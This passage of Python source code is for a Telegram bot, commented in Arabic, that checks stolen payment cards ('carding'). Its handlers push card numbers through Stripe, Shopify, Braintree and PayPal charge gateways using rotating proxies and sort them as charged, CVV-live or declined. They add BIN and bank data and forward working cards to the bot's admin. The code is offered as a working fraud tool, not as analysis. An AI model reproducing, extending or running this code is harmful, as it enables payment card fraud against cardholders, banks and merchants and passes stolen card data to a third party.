            result_type = "#Declined"
            status_emoji = "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃  ❌"
            if gateway_message and gateway_message != "Transaction declined":
                decline_reason = mejor_result_dict.get('message', 'Declined')
                if len(decline_reason) > 50:
                    decline_reason = decline_reason[:50] + "..."
                result_type = f"#𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 - {decline_reason}"
        user_display = f"@{username}" if username else f"User ID: {user_id}"
        sections = [
            ("💳 CARD", card),
            ("✨ STATUS", status_emoji),
            ("📝 RESULT", result_type),
            ("⚙️ GATEWAY", "Mejor [Free]"),
            ("🌐 PROXY", f"{formatted_ip} [LIVE]"),
            ("SEPARATOR", ""),
            ("📊 BIN", bin_format),
            ("🌍 COUNTRY", f"{country} - {emoji}"),
            ("🏦 BANK", bank),
            ("SEPARATOR", ""),
            ("🤵 BY", user_display),
            ("SEPARATOR", ""),
            ("👨‍💻 DEV", "@WTF_Ughh")
        ]
        msg_content = format_bot_message("💳 CARD CHECK RESULT", sections)
        bot.send_message(chat_id, msg_content, parse_mode='HTML')
        if gateway_status == 'approved':
            send_to_admin(card, "CVV", bank, scheme, card_type, country, emoji, "Stripe Auth [Free]", user_id, username, level)
        delay_time = random.randint(45, 60)
        time.sleep(delay_time)
    except Exception as e:
        logging.error(f"Error processing free card {card} for user {user_id}: {e}")
        bot.send_message(chat_id, f"❌ حدث خطأ أثناء فحص البطاقة.")

@bot.message_handler(commands=["fp", ".fp"])
def free_charge_checker(message):
    user_id = message.from_user.id
    if not check_membership(user_id, message.chat.id):
        return
    expiry_time = get_subscription(user_id)
    if expiry_time and user_id != admin_id:   # ← الأدمن بيتخطى الفحص
        try:
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() < expiry_dt:
                bot.reply_to(message, "⚠️ أنت مشترك حاليًا. لا يمكنك استخدام الأمر المجاني. يرجى استخدام الأمر /pp للمشتركين.")
                return
        except:
            pass
    if not free_charge_cooldown.can_proceed(user_id):
        remaining = free_charge_cooldown.get_remaining_time(user_id)
        bot.reply_to(message, f"⏳ يجب عليك الانتظار {remaining} ثانية قبل المحاولة مرة أخرى.")
        return
    input_text = ""
    if message.reply_to_message and message.reply_to_message.text:
        input_text = message.reply_to_message.text
    elif len(message.text.split()) > 1:
        input_text = message.text.split(maxsplit=1)[1].strip()
    else:
        bot.reply_to(message, premium_emoji("❌ يرجى إرسال بطاقة واحدة بعد الأمر مباشرة أو الرد على رسالة تحتوي على بطاقة."))
        return
    cards_to_check = parse_card_formats(input_text)
    if not cards_to_check:
        bot.reply_to(message, premium_emoji("❌ لم يتم العثور على بطاقة صالحة."))
        return
    if len(cards_to_check) > 1:
        bot.reply_to(message, premium_emoji("⚠️ يمكن فحص بطاقة واحدة فقط في الوضع المجاني. سيتم فحص البطاقة الأولى فقط."))
    card_to_check = cards_to_check[0]
    bot.reply_to(message, premium_emoji("🔍 يتم فحص بطاقتك الآن عبر بوابة Stripe Charge 1$ 🔥..."))
    checker_thread = threading.Thread(target=process_free_charge_card, args=(message.chat.id, user_id, card_to_check, message.from_user.username))
    checker_thread.start()

def process_free_charge_card(chat_id, user_id, card, username):
    try:
        time.sleep(random.uniform(0, 1))
        max_attempts = 3
        charge_result_dict = None
        attempt = 0
        while attempt < max_attempts:
            try:
                charge_result_dict = montanadon(card)
                if charge_result_dict and charge_result_dict.get('status') != 'error':
                    break
            except Exception as e:
                logging.warning(f"Attempt {attempt + 1} failed for free charge card {card}: {e}")
            attempt += 1
            if attempt < max_attempts:
                time.sleep(random.uniform(0, 1))
        if not charge_result_dict:
            charge_result_dict = {
                'status': 'error',
                'message': 'Failed to get response after multiple attempts',
                'card_info': {},
                'proxy_ip': 'Device IP'
            }
        errors_logger.info(f"User {user_id} free charge check for {card}... Raw montanadon result: {json.dumps(charge_result_dict, ensure_ascii=False)}")
        gateway_card_info = charge_result_dict.get('card_info', {})
        bank = gateway_card_info.get('bank_name', "N/A")
        scheme = gateway_card_info.get('scheme', "N/A")
        card_type = gateway_card_info.get('type', "N/A")
        country = gateway_card_info.get('country_full_name', "N/A")
        emoji = gateway_card_info.get('country_flag', "🌍")
        level = gateway_card_info.get('level', "N/A")
        bin_format = gateway_card_info.get('bin_format', f"{card[:6]} - {scheme} - {card_type}")
        proxy_ip = charge_result_dict.get('proxy_ip', 'Device IP')
        formatted_ip = format_ip_display(proxy_ip)
        if bank == "N/A" or scheme == "N/A" or card_type == "N/A" or country == "N/A":
            bin_info = get_bin_info(card[:6])
            bank = bin_info['bank'] if bank == "N/A" else bank
            scheme = bin_info['scheme'] if scheme == "N/A" else scheme
            card_type = bin_info['type'] if card_type == "N/A" else card_type
            country = bin_info['country'] if country == "N/A" else country
            emoji = bin_info['emoji'] if emoji == "🌍" else emoji
            level = "Unknown"
        gateway_status = charge_result_dict.get('status', 'declined')
        gateway_message = charge_result_dict.get('message', '').lower()
        result_type_from_gateway = charge_result_dict.get('result_type', '')
        if gateway_status == 'approved':
            if result_type_from_gateway == "CCN" or "cvv2_failure" in gateway_message:
                result_type = "#CCN"
                status_emoji = "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱  ❎"
            elif result_type_from_gateway == "CHARGE" or "charge !" in gateway_message:
                result_type = "#CHARGE"
                status_emoji = "𝐂𝐇𝐀𝐑𝐆𝐄𝐃 💸 🔥"
            elif result_type_from_gateway == "INSUFFICIENT_FUNDS" or "insufficient funds" in gateway_message:
                result_type = "#INSUFFICIENT_FUNDS"
                status_emoji = "𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 𝐅𝐔𝐍𝐃𝐒  ❎"
            elif result_type_from_gateway == "EXPIRED" or "expired" in gateway_message:
                result_type = "#EXPIRED"
                status_emoji = "𝐄𝐗𝐏𝐈𝐑𝐄𝐃  ❎"
            else:
                result_type = "#CVV"
                status_emoji = "𝐂𝐕𝐕 ✅"
        else:
            result_type = "#Declined"
            status_emoji = "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃  ❌"
            if gateway_message:
                decline_reason = charge_result_dict.get('message', 'Declined')
                if len(decline_reason) > 50:
                    decline_reason = decline_reason[:50] + "..."
                result_type = f"#Declined - {decline_reason}"
        user_display = f"@{username}" if username else f"User ID: {user_id}"
        sections = [
            ("💳 CARD", card),
            ("✨ STATUS", status_emoji),
            ("📝 RESULT", result_type),
            ("⚙️ GATEWAY", "Stripe Charge 1$ 🔥 [Free]"),
            ("🌐 PROXY", f"{formatted_ip} [LIVE]"),
            ("SEPARATOR", ""),
            ("📊 BIN", bin_format),
            ("🌍 COUNTRY", f"{country} - {emoji}"),
            ("🏦 BANK", bank),
            ("SEPARATOR", ""),
            ("🤵 BY", user_display),
            ("SEPARATOR", ""),
            ("👨‍💻 DEV", "@WTF_Ughh")
        ]
        msg_content = format_bot_message("💳 CARD CHECK RESULT", sections)
        bot.send_message(chat_id, msg_content, parse_mode='HTML')
        if gateway_status == 'approved' and (result_type_from_gateway in ["CHARGE", "INSUFFICIENT_FUNDS", "CCN", "CVV"] or "cvv2_failure" in gateway_message.lower()):
            send_to_admin_charge(card, result_type[1:], bank, scheme, card_type, country, emoji, "Stripe Charge 1$ 🔥 [Free]", user_id, username, level)
        delay_time = random.randint(45, 60)
        time.sleep(delay_time)
    except Exception as e:
        logging.error(f"Error processing free charge card {card} for user {user_id}: {e}")
        bot.send_message(chat_id, f"❌ حدث خطأ أثناء فحص البطاقة.")

@bot.message_handler(commands=["fch", ".fch"])
def free_charity_checker(message):
    user_id = message.from_user.id
    if not check_membership(user_id, message.chat.id):
        return
    expiry_time = get_subscription(user_id)
    if expiry_time and user_id != admin_id:   # ← الأدمن بيتخطى الفحص
        try:
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() < expiry_dt:
                bot.reply_to(message, "⚠️ أنت مشترك حاليًا. لا يمكنك استخدام الأمر المجاني. يرجى استخدام الأمر /ch للمشتركين.")
                return
        except:
            pass
    if not free_charity_cooldown.can_proceed(user_id):
        remaining = free_charity_cooldown.get_remaining_time(user_id)
        bot.reply_to(message, f"⏳ يجب عليك الانتظار {remaining} ثانية قبل المحاولة مرة أخرى.")
        return
    input_text = ""
    if message.reply_to_message and message.reply_to_message.text:
        input_text = message.reply_to_message.text
    elif len(message.text.split()) > 1:
        input_text = message.text.split(maxsplit=1)[1].strip()
    else:
        bot.reply_to(message, premium_emoji("❌ يرجى إرسال بطاقة واحدة بعد الأمر مباشرة أو الرد على رسالة تحتوي على بطاقة."))
        return
    cards_to_check = parse_card_formats(input_text)
    if not cards_to_check:
        bot.reply_to(message, premium_emoji("❌ لم يتم العثور على بطاقة صالحة."))
        return
    if len(cards_to_check) > 1:
        bot.reply_to(message, premium_emoji("⚠️ يمكن فحص بطاقة واحدة فقط في الوضع المجاني. سيتم فحص البطاقة الأولى فقط."))
    card_to_check = cards_to_check[0]
    bot.reply_to(message, premium_emoji("🔍 يتم فحص بطاقتك الآن عبر بوابة mejor CHARGE 5$..."))
    checker_thread = threading.Thread(target=process_free_charity_card, args=(message.chat.id, user_id, card_to_check, message.from_user.username))
    checker_thread.start()

def process_free_charity_card(chat_id, user_id, card, username):
    try:
        time.sleep(random.uniform(0, 1))
        charity_result_dict = mejorCharge1(card)
        errors_logger.info(f"User {user_id} free charity check for {card}... Raw mejorCharge1 result: {json.dumps(charity_result_dict, ensure_ascii=False)}")
        gateway_card_info = charity_result_dict.get('card_info', {})
        bank = gateway_card_info.get('bank_name', "N/A")
        scheme = gateway_card_info.get('scheme', "N/A")
        card_type = gateway_card_info.get('type', "N/A")
        country = gateway_card_info.get('country_full_name', "N/A")
        emoji = gateway_card_info.get('country_flag', "🌍")
        level = gateway_card_info.get('level', "N/A")
        bin_format = gateway_card_info.get('bin_format', f"{card[:6]} - {scheme} - {card_type}")
        proxy_ip = charity_result_dict.get('proxy_ip', 'Device IP')
        formatted_ip = format_ip_display(proxy_ip)
        if bank == "N/A" or scheme == "N/A" or card_type == "N/A" or country == "N/A":
            bin_info = get_bin_info(card[:6])
            bank = bin_info['bank'] if bank == "N/A" else bank
            scheme = bin_info['scheme'] if scheme == "N/A" else scheme
            card_type = bin_info['type'] if card_type == "N/A" else card_type
            country = bin_info['country'] if country == "N/A" else country
            emoji = bin_info['emoji'] if emoji == "🌍" else emoji
            level = "Unknown"
        gateway_status = charity_result_dict.get('status', 'declined')
        gateway_message = charity_result_dict.get('message', '').lower()
        result_type_from_gateway = charity_result_dict.get('result_type', '')
        if gateway_status == 'approved':
            if result_type_from_gateway == "OTP":
                result_type = "#OTP"
                status_emoji = "𝐎𝐓𝐏 𝐑𝐄𝐐𝐔𝐈𝐑𝐄𝐃 🔑"
            elif result_type_from_gateway == "CHARGE":
                result_type = "#CHARGE"
                status_emoji = "𝐂𝐇𝐀𝐑𝐆𝐄𝐃 💸 🔥"
            elif result_type_from_gateway == "INSUFFICIENT_FUNDS":
                result_type = "#INSUFFICIENT_FUNDS"
                status_emoji = "𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 𝐅𝐔𝐍𝐃𝐒 ❎"
            elif result_type_from_gateway == "CCN":
                result_type = "#CCN"
                status_emoji = "𝗖𝗖𝗡 ❎"
            elif result_type_from_gateway == "CVV":
                result_type = "#CVV"
                status_emoji = "𝐂𝐕𝐕 ✅"
            elif result_type_from_gateway == "EXPIRED":
                result_type = "#EXPIRED"
                status_emoji = "𝐄𝐗𝐏𝐈𝐑𝐄𝐃 ❎"
            else:
                result_type = "#CVV"
                status_emoji = "𝐂𝐕𝐕 ✅"
        else:
            result_type = "#Declined"
            status_emoji = "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃  ❌"
            if gateway_message:
                decline_reason = charity_result_dict.get('message', 'Declined')
                if len(decline_reason) > 50:
                    decline_reason = decline_reason[:50] + "..."
                result_type = f"#Declined - {decline_reason}"
        user_display = f"@{username}" if username else f"User ID: {user_id}"
        sections = [
            ("💳 CARD", card),
            ("✨ STATUS", status_emoji),
            ("📝 RESULT", result_type),
            ("⚙️ GATEWAY", "mejor CHARGE 5$ [Free]"),
            ("🌐 PROXY", f"{formatted_ip} [LIVE]"),
            ("SEPARATOR", ""),
            ("📊 BIN", bin_format),
            ("🌍 COUNTRY", f"{country} - {emoji}"),
            ("🏦 BANK", bank),
            ("SEPARATOR", ""),
            ("🤵 BY", user_display),
            ("SEPARATOR", ""),
            ("👨‍💻 DEV", "@WTF_Ughh")
        ]
        msg_content = format_bot_message("💳 CARD CHECK RESULT", sections)
        bot.send_message(chat_id, msg_content, parse_mode='HTML')
        if gateway_status == 'approved' and result_type_from_gateway in ["CHARGE", "INSUFFICIENT_FUNDS", "CCN", "CVV", "OTP", "EXPIRED"]:
            send_to_admin_charge(card, result_type[1:], bank, scheme, card_type, country, emoji, "mejor CHARGE 5$ [Free]", user_id, username, level)
        delay_time = random.randint(45, 60)
        time.sleep(delay_time)
    except Exception as e:
        logging.error(f"Error processing free charity card {card} for user {user_id}: {e}")
        bot.send_message(chat_id, f"❌ حدث خطأ أثناء فحص البطاقة.")

@bot.message_handler(commands=["stop", ".stop"])
def stop_scan(message):
    user_id = message.from_user.id

    # ── نضّف أي حالة معلقة ──
    settings_state.pop(user_id, None)
    globalyo_pending.pop(user_id, None)
    stripe3ds_pending.pop(user_id, None)

    if user_id == admin_id:
        n = stop_all_admin_checkers()
        if n:
            bot.reply_to(message, f"🛑 Stopped {n} running scan(s).")
        else:
            bot.reply_to(message, "You don't have any active scans to stop.")
    elif is_user_busy(user_id):
        active_checkers[user_id].stop()
        bot.reply_to(message, "Your scan has been stopped successfully. 🚫")
    else:
        bot.reply_to(message, "You don't have any active scans to stop.")

class ShopiChecker:
    def __init__(self, bot_instance, user_id, message_context):
        self.bot_instance = bot_instance
        self.user_id = user_id
        self.message_context = message_context
        self._stop_event = threading.Event()
        self._pause_event = threading.Event()
        self._pause_event.set() 
        self.stats = {
            'charged': 0, 'approved': 0, 'declined': 0,
            'total': 0, 'processed': 0, 'start_time': time.time()
        }
        self.processing_message_id = None
        self.is_single_card = False
        self.sites = load_sites()
        # ← بروكسيات المستخدم من ملفه الشخصي
        self.proxies = get_gateway_proxies(user_id, 'shopify')
        self.charged_cards = []
        self.approved_cards = []
        self.dead_cards = []
        self.current_card = "Waiting..."
        self.last_response = "Starting..."
        self.ui_lock = threading.Lock()
        self.ui_last_update = 0

    def stop(self):
        self._stop_event.set()
        self._pause_event.set()

    def pause(self): self._pause_event.clear()
    def resume(self): self._pause_event.set()
    def is_stopped(self): return self._stop_event.is_set()

    def update_processing_message(self, cc=None, response=None, force=False):
        with self.ui_lock:
            if cc: self.current_card = cc
            if response: self.last_response = response
            now = time.time()
            if not force and (now - self.ui_last_update < 8.0):
                return
            self.ui_last_update = now
            elapsed = int(now - self.stats['start_time'])
            hours, minutes, seconds = elapsed // 3600, (elapsed % 3600) // 60, elapsed % 60
            progress_text = f"""<b>⚡💳 ㅤ#𝒮𝒽𝑜𝓅𝒾𝒾𝒾  💳⚡</b>
<b>━━━━━━━━━━━━━━━━━</b>
<b>⚡💠 𝐏𝐫𝐨𝐠𝐫𝐞𝐬𝐬</b>
<blockquote>💳 Total: {self.stats['total']} | 🔥 Charged: {self.stats['charged']} | ✅ Live: {self.stats['approved']} | ❌ Dead: {self.stats['declined']}</blockquote>
<blockquote>📊 Checked: {self.stats['processed']}/{self.stats['total']}</blockquote>
<blockquote>🌐 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: 🔥 Shopify</blockquote>
<blockquote>⏱️ Time: {hours}h {minutes}m {seconds}s</blockquote>
<b>━━━━━━━━━━━━━━━━━</b>"""
            mes = types.InlineKeyboardMarkup(row_width=2)
            status_display = f"• {self.current_card} | {self.last_response[:20]} •"
            mes.row(types.InlineKeyboardButton(status_display, callback_data="ignore", style="success", icon_custom_emoji_id="5409048419211682843"))
            mes.add(
                types.InlineKeyboardButton("Pause", callback_data=f"psh_{self.user_id}", style="primary", icon_custom_emoji_id="5359543311897998264"),
                types.InlineKeyboardButton("Resume", callback_data=f"rsh_{self.user_id}", style="primary", icon_custom_emoji_id="5039937555403899813")
            )
            mes.add(types.InlineKeyboardButton("Stop", callback_data=f"stop_{self.user_id}", style="danger", icon_custom_emoji_id="6084515769780013003"))
            try:
                if not self.processing_message_id:
                    msg = self.bot_instance.send_message(self.user_id, premium_emoji(progress_text), reply_markup=mes, parse_mode='html')
                    self.processing_message_id = msg.message_id
                else:
                    self.bot_instance.edit_message_text(chat_id=self.user_id, message_id=self.processing_message_id, text=premium_emoji(progress_text), reply_markup=mes, parse_mode='html')
            except Exception as e:
                logging.error(f"Error updating progress message for Shopify: {e}")
                self.processing_message_id = None

    def run(self, cards):
        self.stats['total'] = len(cards)
        self.is_single_card = (len(cards) == 1)
        from concurrent.futures import ThreadPoolExecutor
        def process_card(cc):
            if self.is_stopped(): return
            self._pause_event.wait()
            if not self.is_single_card:
                self._stop_event.wait(random.uniform(0.5, 1.5))
            result = check_card_with_retry_sync(
                cc, self.sites, self.proxies,
                stop_checker=self.is_stopped
            )
            res_msg_upper = result.get('message', '').upper()
            failed_proxy = result.get('proxy')
            failed_site = result.get('site')
            from gates.shopify.shopi import (remove_dead_proxy, remove_dead_site,
                                    cool_down_proxy, note_proxy_failure,
                                    note_proxy_success)
            res_msg_lower = result.get('message', '').lower()

            # ── 429 FIRST — proxy is healthy, just upstream rate-limited ──
            if '429' in res_msg_lower:
                print(f"[-] Rate Limit (429) | Proxy: {failed_proxy} | Site: {failed_site} -> Cooling Proxy (180s)")
                if failed_proxy:
                    cool_down_proxy(failed_proxy, seconds=180)

            # ── 400 from CONNECT tunnel = broken proxy config ──
            elif ('connect tunnel' in res_msg_lower and 'response 400' in res_msg_lower):
                print(f"[-] Bad Proxy Config (400) | Proxy: {failed_proxy} -> Confirming")
                if failed_proxy and note_proxy_failure(failed_proxy, threshold=2):
                    remove_dead_proxy(failed_proxy)

            # ── 407 = proxy requires auth / wrong creds ──
            elif 'response 407' in res_msg_lower:
                print(f"[-] Proxy Auth Failed (407) | Proxy: {failed_proxy} -> Removing")
                if failed_proxy:
                    remove_dead_proxy(failed_proxy)   # auth غلط = ميت أكيد

            # ── Real dead proxy: timeout / reset / refused ──
            elif any(err in res_msg_lower for err in
                     ['curl: (28)', 'timed out', 'connection reset',
                      'connection refused', 'read timeout']):
                print(f"[-] Dead Proxy (timeout/reset) | Proxy: {failed_proxy} -> Confirming")
                if failed_proxy and note_proxy_failure(failed_proxy, threshold=2):
                    remove_dead_proxy(failed_proxy)

            # ── Otherwise: it's the site's fault ──
            elif result.get('status') == 'Site Error':
                print(f"[!] Real Site Error | Site: {failed_site}")
                if failed_site:
                    remove_dead_site(failed_site)

            # ── success path: clear the failure counter ──
            if result.get('status') in ('Charged', 'Approved') and failed_proxy:
                note_proxy_success(failed_proxy)

            with threading.Lock():
                self.stats['processed'] += 1
                status, res_msg = result.get('status'), result.get('message', '')
                if status == 'Charged':
                    self.stats['charged'] += 1
                    self.charged_cards.append(result)
                elif status == 'Approved':
                    self.stats['approved'] += 1
                    self.approved_cards.append(result)
                else:
                    self.stats['declined'] += 1
                    self.dead_cards.append(result)
            self.update_processing_message(cc, res_msg_upper)
            if (self.is_single_card or status in ['Charged', 'Approved']):
                from gates.shopify.shopi import get_bin_info_sync
                brand, bin_type, level, bank, country, flag = get_bin_info_sync(cc[:6])
                if status == "Charged":
                    emoji, status_text = "🔥", "𝐂𝐡𝐚𝐫𝐠𝐞𝐝"
                elif status == "Approved":
                    emoji, status_text = "✅", "𝐋𝐢𝐯𝐞"
                else:
                    emoji, status_text = "❌", "𝐃𝐞𝐚𝐝"
                hit_msg = f"""<b>⚡💳 ㅤ#𝒮𝒽𝑜𝓅𝒾𝒾𝒾  💳⚡</b>
━━━━━━━━━━━━━━━━━
🔥💠 <b>{"𝐇𝐢𝐭 𝐅𝐨𝐮𝐧𝐝!" if status != "Dead" else "𝐑𝐞𝐬𝐮𝐥𝐭"}</b>
<blockquote>{emoji} Status: {status_text}</blockquote>
	<blockquote>💳 Card: <code>{cc}</code></blockquote>
	<blockquote>📝 Response: {res_msg[:150]}</blockquote>
	<blockquote>🌐 Site: <code>{format_ip_display(result.get('site', ''))}</code></blockquote>
	<blockquote>🌐 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: 🔥 {result.get('gateway', 'Shopify')} | 💰 {result.get('price', '-')}</blockquote>
━━━━━━━━━━━━━━━━━
🎯💠 <b>𝐁𝐈𝐍 𝐈𝐧𝐟𝐨</b>
<code>𝗕𝗜𝗡 𝗜𝗻𝗳𝗼: {brand} - {bin_type} - {level}
𝗕𝗮𝗻𝗸: {bank}
𝗖𝗼𝘂𝗻𝘁𝗿𝘆: {country} {flag}</code>
━━━━━━━━━━━━━━━━━
🤖 <b>Bot By: <a href="tg://user?id=1296125724">WTF_Ughh</a></b>"""
                try:
                    self.bot_instance.send_message(self.user_id, premium_emoji(hit_msg), parse_mode='html')
                except Exception as e:
                    logging.error(f"Error sending premium message: {e}")
                    try:
                        self.bot_instance.send_message(self.user_id, hit_msg, parse_mode='html')
                    except: pass
        last_ui_update = 0
        if self.is_single_card:
            max_workers = 1
        else:
            max_workers = min(len(cards), 8)
        executor = ThreadPoolExecutor(max_workers=max_workers)
        try:
            futures = [executor.submit(process_card, cc) for cc in cards]
            import concurrent.futures
            for future in concurrent.futures.as_completed(futures):
                if self.is_stopped():
                    break
                try:
                    future.result()
                except Exception as e:
                    logging.error(f"Error in future result: {e}")
                now = time.time()
                if now - last_ui_update >= 1.0:
                    self.update_processing_message(f"Processing... [{self.stats['processed']}/{self.stats['total']}]")
                    last_ui_update = now
        finally:
            executor.shutdown(wait=False, cancel_futures=True)
        elapsed = int(time.time() - self.stats['start_time'])
        hours, minutes, seconds = elapsed // 3600, (elapsed % 3600) // 60, elapsed % 60
        hits_text = ""
        if self.charged_cards:
            for r in self.charged_cards[:5]:
                hits_text += f"✅ ` {r["card"]}`\n"
        if self.approved_cards:
            for r in self.approved_cards[:5]:
                hits_text += f"🔥 ` {r["card"]}`\n"
        if not hits_text:
            hits_text = "No hits found"
        gateway_display = "Shopify"
        if self.charged_cards: gateway_display = self.charged_cards[0].get("gateway", "Shopify")
        elif self.approved_cards: gateway_display = self.approved_cards[0].get("gateway", "Shopify")
        summary = f"""<b>⚡💳 ㅤ#𝒮𝒽𝑜𝓅𝒾𝒾𝒾  💳⚡</b>
<b>━━━━━━━━━━━━━━━━━</b>
<b>⚡💠 𝐑𝐞𝐬𝐮𝐥𝐭𝐬</b>
<blockquote>💳 Total: {self.stats["total"]} | 🔥 Charged: {self.stats["charged"]} | ✅ Live: {self.stats["approved"]} | ❌ Dead: {self.stats["declined"]}</blockquote>
<blockquote>🌐 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: 🔥 {gateway_display}</blockquote>
<blockquote>⏱️ Time: {hours}h {minutes}m {seconds}s</blockquote>
<b>━━━━━━━━━━━━━━━━━</b>
<b>🎯💠 𝐇𝐢𝐭𝐬</b>
<blockquote>{hits_text}</blockquote>
<b>━━━━━━━━━━━━━━━━━</b>
🤖 <b>Bot By: <a href="tg://user?id=1296125724">ㅤㅤWTF_Ughh</a></b>"""
        try:
            if self.processing_message_id:
                self.bot_instance.delete_message(self.user_id, self.processing_message_id)
        except: pass
        if not self.is_single_card:
            try:
                self.bot_instance.send_message(self.user_id, premium_emoji(summary), parse_mode='html')
            except Exception as e:
                logging.error(f"Error sending premium summary: {e}")
                try:
                    self.bot_instance.send_message(self.user_id, summary, parse_mode='html')
                except: pass
        try:
            _approved = [r.get('card') for r in (self.charged_cards + self.approved_cards) if r.get('card')]
            send_approved_summary_file(self.bot_instance, self.user_id, "Shopify", _approved, force=False)
        except Exception as _e:
            logging.error(f"[ShopiChecker] summary failed: {_e}")
        with user_locks_lock:
            if self.user_id in user_locks: del user_locks[self.user_id]
        unregister_checker(self.user_id, self)
class BraintreeChecker:
    def __init__(self, bot_instance, user_id, message_context, gateway_func=None, gateway_key='braintree', vbv_filter=None):
        self.bot_instance = bot_instance
        self.user_id = user_id
        self.message_context = message_context
        self._stop_event = threading.Event()
        self.stats = {'cvv': 0, 'declined': 0, 'total': 0, 'processed': 0}
        self.status_message_id = None
        self.processing_message_id = None
        self.thread = None
        self.end_time = None
        self.is_single_card = False
        self.is_first_card = True
        self.current_result = "Starting..."
        self.gateway_func = gateway_func
        self.vbv_filter = vbv_filter
        self.gateway_key = gateway_key
        self.skip_admin_alert = (gateway_key == 'braintree_vbv')
        self.proxies = get_gateway_proxies(user_id, gateway_key)
        self.approved_cards = []
        _lbl = {'braintree': 'Braintree Auth',
        'braintree_vbv': 'Braintree VBV',
        'authnet': 'NMI $10',
        'braintree_1usd': 'Braintree $1 Charge',
        'stripe_2usd': 'Angels Envy',
        'bt_612': 'Braintree PayPal',
        'paypal_7usd': 'PayPal $7 Charge'}
        self.gateway_label = _lbl.get(gateway_key, 'Braintree Auth')
    def stop(self):
        self._stop_event.set()
        self.end_time = time.time()
    def is_stopped(self):
        return self._stop_event.is_set()
    def update_status(self):
        pass
    def update_processing_message(self, cc):
        mes = types.InlineKeyboardMarkup(row_width=1)
        cm1 = types.InlineKeyboardButton(f"• {cc} | {self.current_result[:30]} •", callback_data='_u8_ignore', style="primary")
        cm2 = types.InlineKeyboardButton(f"Approved : [ {self.stats['cvv']} ]", callback_data='_x_ignore_cvv', style="success", icon_custom_emoji_id="5888604607554262373")
        cm3 = types.InlineKeyboardButton(f"Declined : [ {self.stats['declined']} ]", callback_data='_x_ignore_dead', style="danger", icon_custom_emoji_id="5042112436648281096")
        cm4 = types.InlineKeyboardButton(progress_bar((self.stats['processed'] / self.stats['total'] * 100) if self.stats['total'] else 0), callback_data='_x_ignore_rem', style="primary", icon_custom_emoji_id="5382194935057372936")
        cm5 = types.InlineKeyboardButton("Stop", callback_data=f'stop_{self.user_id}', style="danger", icon_custom_emoji_id="6084515769780013003")
        mes.add(cm1, cm2, cm3, cm4, cm5)
        text_content = premium_emoji(
            f"⏳ <b>Wait for processing...</b>\n\n"
            f"👑 <b>By:</b> @WTF_Ughh\n"
            f"⚙️ <b>Gateway:</b> {self.gateway_label} ⚡"
        )
        try:
            if not self.processing_message_id:
                msg = self.bot_instance.send_message(self.user_id, text_content, reply_markup=mes, parse_mode='HTML')
                self.processing_message_id = msg.message_id
            else:
                self.bot_instance.edit_message_text(chat_id=self.user_id, message_id=self.processing_message_id, text=text_content, reply_markup=mes)
        except Exception as e:
            logging.warning(f"Failed to update processing message for user {self.user_id}: {e}")
            self.processing_message_id = None
    def process_card(self, cc):
        if self.is_stopped(): return
        expiry_time = get_subscription(self.user_id)
        if not expiry_time:
            try:
                self.bot_instance.send_message(self.user_id, "Your Braintree subscription has ended. Stopping scan.")
            except Exception as e_send:
                logging.warning(f"Failed to send subscription message to {self.user_id}: {e_send}")
            self.stop()
            return False
        try:
            if self.is_first_card:
                logging.info(f"First card for user {self.user_id}, adding extra delay...")
                time.sleep(random.uniform(0, 1))
                self.is_first_card = False
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() >= expiry_dt:
                try:
                    self.bot_instance.send_message(self.user_id, "Your subscription expired during the scan. Stopping.")
                except Exception as e_send:
                     logging.warning(f"Failed to send subscription expired during scan message to {self.user_id}: {e_send}")
                remove_subscription(self.user_id)
                self.stop()
                return False
            gw_func = self.gateway_func or mejorbrain

            # "" = Direct إجباري | "ip:port" = proxy محدد
            if self.proxies:
                proxy_to_use = random.choice(self.proxies)
            else:
                proxy_to_use = ""

            try:
                mejor_result_dict = gw_func(ccx=cc, proxy_str=proxy_to_use)
            except TypeError:
                mejor_result_dict = gw_func(ccx=cc)
            errors_logger.info(f"User {self.user_id} paid check for {cc}... Raw Braintree result: {json.dumps(mejor_result_dict, ensure_ascii=False)}")
            gateway_card_info = mejor_result_dict.get('card_info', {})
            bank = gateway_card_info.get('bank_name', "Unknown Bank")
            scheme = gateway_card_info.get('scheme', "Unknown")
            card_type = gateway_card_info.get('type', "Unknown")
            country = gateway_card_info.get('country_full_name', "Unknown Country")
            emoji = gateway_card_info.get('country_flag', "🌍")
            level = gateway_card_info.get('level', "Unknown")
            proxy_ip = mejor_result_dict.get('proxy_ip', 'Device IP')
            formatted_ip = format_ip_display(proxy_ip)
            if (bank in ("Unknown Bank", "", None)
                    or scheme in ("Unknown", "", None)
                    or card_type in ("Unknown", "", None)):
                bin_info_fallback = get_bin_info(cc[:6])
                if bank in ("Unknown Bank", "", None):  bank = bin_info_fallback['bank']
                if scheme in ("Unknown", "", None):      scheme = bin_info_fallback['scheme']
                if card_type in ("Unknown", "", None):   card_type = bin_info_fallback['type']
                if country in ("Unknown Country", "", None): country = bin_info_fallback['country']
                if emoji in ("🌍", "", None):            emoji = bin_info_fallback['emoji']

            # ✨ RECOMPUTE bin_format بعد الـ fallback (ده الحل الأساسي)
            level = gateway_card_info.get('level') or "Unknown"
            if level and level not in ("Unknown", "unknown"):
                bin_format = f"{cc[:6]} - {scheme} - {level} - {card_type}"
            else:
                bin_format = f"{cc[:6]} - {scheme} - {card_type}"
            self.stats['processed'] += 1
            self.update_status()
            gateway_status = mejor_result_dict.get('status', 'declined')
            
            gateway_message = mejor_result_dict.get('message', '')
